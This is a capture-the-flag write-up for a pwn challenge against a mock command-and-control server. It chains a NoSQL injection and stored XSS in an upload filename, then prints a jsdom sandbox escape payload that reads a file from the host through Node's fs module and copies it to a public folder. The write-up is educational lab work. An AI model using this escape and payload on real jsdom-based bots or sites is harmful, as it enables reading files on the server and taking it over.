# The Projection

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | pwn |
| Points | 200 (29 solves) |
| Flag | `HLB2026{...}` |

> Brisez le C2

Same mission as [Gingembre](../../web/gingembre/), *Inception*, and the same target: the attacker's command-and-control server, *Spectre*. Gingembre got us admin on its web panel and code execution through the admin bot. This challenge wants a file from the machine itself: `/home/svc/user.txt`.

## Reusing the Gingembre chain

The steps to get there are the same as in Gingembre:

1. log in with the NoSQL injection in the `$where` predicate;
2. read `analyst`'s reset token through an error message;
3. start a password reset and upload an avatar whose **filename** contains HTML;
4. the admin bot, which runs in jsdom, opens the list of reset requests, and the template prints the filename without escaping it.

Only the content of the filename changes.

## The payload in the filename

```html
"><script>
const process = window.constructor.constructor('return process')();
const fs = process.getBuiltinModule('fs');
const data = fs.readFileSync('/home/svc/user.txt', 'utf8');
fs.writeFileSync('/opt/spectre/public/uploads/projection.txt', data);
</script><x a=".png
```

Line by line:

- `">` closes the HTML attribute the filename is printed in, so what follows is read as new HTML.
- `window.constructor.constructor('return process')()` is the jsdom escape from Gingembre: `window.constructor.constructor` is `Function`, and a function built with it runs in Node's context, where `process` exists.
- `process.getBuiltinModule('fs')` gets Node's filesystem module directly from `process`. We can't use `require` from inside a page script, and this recent Node API doesn't need it.
- The script reads the flag file and writes a copy into `/opt/spectre/public/uploads/`, a folder the web app serves to anyone.
- `<x a=".png` opens a dummy tag and attribute that swallow the rest of the original markup. It also keeps `.png` at the end of the filename, most likely so the upload is still accepted as an image.

## Fetching the result

Once the bot has opened the list, the copy is on the web server:

```bash
curl -sk -H 'Host: spectre.lynx-varelid.var' \
  https://127.0.0.1:9443/uploads/projection.txt
```

The file contains the flag for The Projection.

The challenge is in the pwn category, but nothing here is memory corruption. "Breaking the C2" meant escaping jsdom's sandbox and using Node's own file APIs.
